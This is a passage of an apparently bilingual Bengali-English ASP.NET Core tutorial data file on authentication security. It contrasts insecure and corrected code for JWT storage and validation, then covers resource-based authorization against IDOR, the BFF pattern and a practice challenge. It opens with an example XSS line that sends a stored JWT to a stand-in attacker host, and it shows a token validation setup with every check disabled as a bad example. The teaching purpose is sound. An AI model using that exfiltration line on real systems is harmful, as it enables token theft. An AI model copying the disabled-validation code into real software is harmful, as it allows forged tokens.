// Any XSS script runs: fetch("https://attacker.test/steal?t=" + localStorage.getItem("jwt"))
app.MapPost("/login", () => TypedResults.Ok(new
{
    jwt = CreateJwt(expiresInDays: 30) // Stolen token stays valid for 30 days!
}));`,
          errorOutput: `Security Audit FAIL [OWASP A07]: Long-lived bearer token exposed to XSS in localStorage with no revocation path.`,
          correctCode: `// FIX: Keep Access Token short-lived (10 min in memory) and put Rotating Refresh Token in HttpOnly cookie!
http.Response.Cookies.Append("refresh_token", opaqueRefreshToken, new CookieOptions
{
    HttpOnly = true,
    Secure = true,
    SameSite = SameSiteMode.Strict,
    Path = "/api/v1/auth/refresh",
    Expires = DateTimeOffset.UtcNow.AddDays(7)
});`,
          explanation: {
            bn: "`localStorage` থেকে যেকোনো ইনজেক্টেড জাভাস্ক্রিপ্ট (XSS) টোকেন চুরি করতে পারে এবং দীর্ঘমেয়াদী JWT রিভোক করাও কঠিন। স্বল্পমেয়াদী Access Token (মেমোরিতে) + `HttpOnly; Secure; SameSite=Strict` Rotating Refresh কুকি (বা BFF কুকি প্যাটার্ন) ব্যবহার করো।",
            en: "Tokens in `localStorage` are one XSS bug away from permanent account takeover. Use short-lived access tokens paired with `HttpOnly; Secure; SameSite=Strict` rotating refresh cookies (or a Backend-for-Frontend cookie session).",
          },
        },
        {
          title: {
            bn: "Trap 3: দুর্বল `TokenValidationParameters` (`ValidateIssuer = false` বা `alg: none` / দুর্বল কী)",
            en: "Trap 3: Weak `TokenValidationParameters` Allowing Token Forgery (`alg: none` / Missing Checks)",
          },
          severity: "security",
          lang: "csharp",
          incorrectCode: `// CATASTROPHIC BUG: Disabling validation flags or accepting weak/unsigned tokens!
options.TokenValidationParameters = new TokenValidationParameters
{
    ValidateIssuer = false,
    ValidateAudience = false,
    ValidateLifetime = false,        // Expired stolen tokens work forever!
    RequireSignedTokens = false      // Allows alg: "none" forged admin tokens!
};`,
          errorOutput: `Security Audit CRITICAL: Attacker forged {"sub":"admin","role":"Admin"} with {"alg":"none"} and bypassed authentication!`,
          correctCode: `// FIX: Enforce every validation flag + explicit ValidAlgorithms + >=256-bit secret!
options.TokenValidationParameters = new TokenValidationParameters
{
    ValidateIssuer = true,
    ValidIssuer = issuer,
    ValidateAudience = true,
    ValidAudience = audience,
    ValidateLifetime = true,
    RequireSignedTokens = true,
    ValidateIssuerSigningKey = true,
    IssuerSigningKey = signingKey,
    ValidAlgorithms = [SecurityAlgorithms.HmacSha256],
    ClockSkew = TimeSpan.FromSeconds(30)
};`,
          explanation: {
            bn: "`RequireSignedTokens = false` করলে আক্রমণকারী সিগনেচার ছাড়াই `{\"alg\":\"none\"}` লিখে নিজেকে `Admin` বানিয়ে ঢুকে পড়তে পারে! আর `ValidateAudience`/`ValidateIssuer` বন্ধ থাকলে অন্য অ্যাপের টোকেন দিয়ে তোমার API-তে ঢোকা সম্ভব হয়।",
            en: "Disabling `RequireSignedTokens`, `ValidateIssuer`, `ValidateAudience`, or `ValidateLifetime` opens the door to `alg: none` forgery, cross-service token replay, and immortal stolen tokens.",
          },
        },
      ],
      advancedDive: {
        heading: {
          bn: "রিসোর্স-ভিত্তিক Authorization (IDOR প্রতিরক্ষা) ও BFF আর্কিটেকচার",
          en: "Resource-Based Authorization (Defeating IDOR) & the BFF Pattern",
        },
        intro: {
          bn: "লগইন করা থাকলেই ইউজার অন্য ইউজারের ইনভয়েস দেখতে পারবে না! OWASP-এর #1 দুর্বলতা **Broken Object Level Authorization (IDOR)** আটকাতে রিসোর্স-ভিত্তিক পলিসি অপরিহার্য।",
          en: "Being authenticated does not mean you may read someone else's invoice. Resource-based authorization defeats OWASP's #1 API vulnerability: Broken Object Level Authorization (IDOR).",
        },
        blocks: [
          {
            title: {
              bn: "১. `IAuthorizationService.AuthorizeAsync(user, resource, policy)` দিয়ে IDOR বন্ধ করা",
              en: "1. Preventing IDOR With `IAuthorizationService.AuthorizeAsync`",
            },
            body: {
              bn: "`GET /api/v1/invoices/905` কল করলে প্রথমে ডেটাবেস থেকে ইনভয়েস লোড করে তারপর যাচাই করতে হয় `invoice.OwnerId == userId` কি না। ASP.NET Core-এর `IAuthorizationService` দিয়ে এই মালিকানা চেক এক জায়গায় পুনর্ব্যবহারযোগ্য করা যায়।",
              en: "Load the target entity first, then invoke `IAuthorizationService.AuthorizeAsync(user, invoice, \"InvoiceOwner\")` so ownership logic lives in one auditable handler.",
            },
            lang: "csharp",
            code: `using System.Security.Claims;
using Microsoft.AspNetCore.Authorization;

public sealed record Invoice(int Id, string OwnerId, decimal Amount);
public sealed class SameOwnerRequirement : IAuthorizationRequirement;

public sealed class InvoiceOwnerHandler
    : AuthorizationHandler<SameOwnerRequirement, Invoice>
{
    protected override Task HandleRequirementAsync(
        AuthorizationHandlerContext context,
        SameOwnerRequirement requirement,
        Invoice resource)
    {
        string? callerId = context.User.FindFirstValue(ClaimTypes.NameIdentifier);
        if (callerId == resource.OwnerId || context.User.IsInRole("Admin"))
            context.Succeed(requirement);

        return Task.CompletedTask;
    }
}`,
          },
          {
            title: {
              bn: "২. SPA-এর জন্য আধুনিক BFF (Backend-for-Frontend) প্যাটার্ন",
              en: "2. The Modern BFF Pattern for Browser SPAs",
            },
            body: {
              bn: "সবচেয়ে উচ্চ নিরাপত্তার ওয়েব অ্যাপে (ব্যাংকিং, হেলথকেয়ার) ব্রাউজারে কোনো JWT-ই পাঠানো হয় না! বরং একটি ASP.NET Core BFF সার্ভার `HttpOnly; Secure; SameSite=Strict` কুকি দিয়ে ব্রাউজারের সেশন চালায় এবং সার্ভার-টু-সার্ভার কলে ব্যাকএন্ড API-তে JWT যুক্ত করে দেয় — এতে ব্রাউজারে টোকেন চুরির সারফেস পুরোপুরি শূন্য হয়ে যায়।",
              en: "For high-assurance SPAs, the Backend-for-Frontend (BFF) pattern keeps all OAuth/JWT tokens strictly server-side while the browser holds only an `HttpOnly; Secure; SameSite=Strict` session cookie.",
            },
          },
        ],
        checklist: [
          {
            bn: "পাইপলাইনে `app.UseAuthentication()` সবসময় `app.UseAuthorization()`-এর আগে রাখো।",
            en: "Always invoke `app.UseAuthentication()` before `app.UseAuthorization()`.",
          },
          {
            bn: "`TokenValidationParameters`-এ `Issuer`, `Audience`, `Lifetime`, `SigningKey` এবং `ValidAlgorithms` — পাঁচটিই কঠোরভাবে এনফোর্স করো।",
            en: "Enforce Issuer, Audience, Lifetime, SigningKey, and explicit `ValidAlgorithms` on every JWT verifier.",
          },
          {
            bn: "পাসওয়ার্ডের জন্য ASP.NET Core Identity `PasswordHasher<T>` (অথবা Argon2id) ব্যবহার করো — কখনো প্লেইন SHA-256 নয়।",
            en: "Hash passwords with ASP.NET Core Identity's `PasswordHasher<T>` (salted PBKDF2) or Argon2id—never raw SHA-256.",
          },
          {
            bn: "কখনোই ব্রাউজারের `localStorage`-এ দীর্ঘমেয়াদী JWT রেখো না; Rotating `HttpOnly; Secure; SameSite=Strict` কুকি ব্যবহার করো।",
            en: "Never store long-lived tokens in `localStorage`; use short-lived access tokens with rotating `HttpOnly; Secure; SameSite=Strict` cookies.",
          },
        ],
      },
      practicePrompt: {
        title: {
          bn: "মিনি চ্যালেঞ্জ: `TenantAccessRequirement` কাস্টম পলিসি হ্যান্ডলার লেখো",
          en: "Mini Challenge: Write a `TenantAccessRequirement` Authorization Handler",
        },
        prompt: {
          bn: "একটি মাল্টি-টেন্যান্ট SaaS API-তে `Document(int Id, string TenantId)` রিসোর্সের জন্য `SameTenantRequirement : IAuthorizationRequirement` ও `DocumentTenantHandler : AuthorizationHandler<SameTenantRequirement, Document>` লেখো যা শুধু তখনই `Succeed` করবে যখন `context.User`-এর `\"tenant_id\"` ক্লেইম `document.TenantId`-এর সাথে মেলে (অথবা ইউজারের `\"SuperAdmin\"` রোল থাকে)।",
          en: "For a multi-tenant SaaS API, implement `SameTenantRequirement : IAuthorizationRequirement` and `DocumentTenantHandler : AuthorizationHandler<SameTenantRequirement, Document>` that succeeds only when the caller's `\"tenant_id\"` claim matches `resource.TenantId` (or the caller is in the `\"SuperAdmin\"` role).",
        },
        hint: {
          bn: "`context.User.FindFirstValue(\"tenant_id\")` এবং `string.Equals(..., StringComparison.Ordinal)` দিয়ে চেক করে `context.Succeed(requirement)` ডাকো।",
          en: "Compare `context.User.FindFirstValue(\"tenant_id\")` against `resource.TenantId` with `StringComparison.Ordinal`, and allow `context.User.IsInRole(\"SuperAdmin\")`.",
        },
        lang: "csharp",
        sampleSolution: `using System.Security.Claims;
using Microsoft.AspNetCore.Authorization;

public sealed record Document(int Id, string TenantId, string Title);

public sealed class SameTenantRequirement : IAuthorizationRequirement;

public sealed class DocumentTenantHandler
    : AuthorizationHandler<SameTenantRequirement, Document>
{
    protected override Task HandleRequirementAsync(
        AuthorizationHandlerContext context,
        SameTenantRequirement requirement,
        Document resource)
    {
        if (context.User.IsInRole("SuperAdmin"))
        {
            context.Succeed(requirement);
            return Task.CompletedTask;
        }

        string? userTenant = context.User.FindFirstValue("tenant_id");
        if (!string.IsNullOrEmpty(userTenant) &&
            string.Equals(userTenant, resource.TenantId, StringComparison.Ordinal))
        {
            context.Succeed(requirement);
        }

        return Task.CompletedTask;
    }
}`,
      },
      nextBridge: {
        text: {
          bn: "তোমার ASP.NET Core API এখন সুরক্ষিত — পরিচয় যাচাই, কাস্টম পলিসি ও নিরাপদ টোকেন আর্কিটেকচার সম্পূর্ণ! **কিন্তু ট্রাফিক হঠাৎ ১০ গুণ বাড়লে বা কোনো ডাউনস্ট্রিম সার্ভিস স্লো হয়ে গেলে তোমার API কীভাবে টিকে থাকবে?** চলো পরের অধ্যায়ে শিখি Caching (`IMemoryCache`, `HybridCache`), Rate Limiting, এবং Polly Resilience!",
          en: "Your ASP.NET Core API is now locked down with strict JWT validation, Identity hashing, and Policy-based authorization! **Next up: how do you keep it blazingly fast and resilient when traffic spikes 10x or an upstream dependency stalls?** Let's explore Caching, Rate Limiting, and Polly Resilience!",
        },
        nextSlug: "dotnet-caching-resilience-polly",
        nextTitle: {
          bn: "Caching, Rate Limiting ও Polly Resilience",
          en: "Caching, Rate Limiting & Polly Resilience",
        },
      },
    },
  },
];
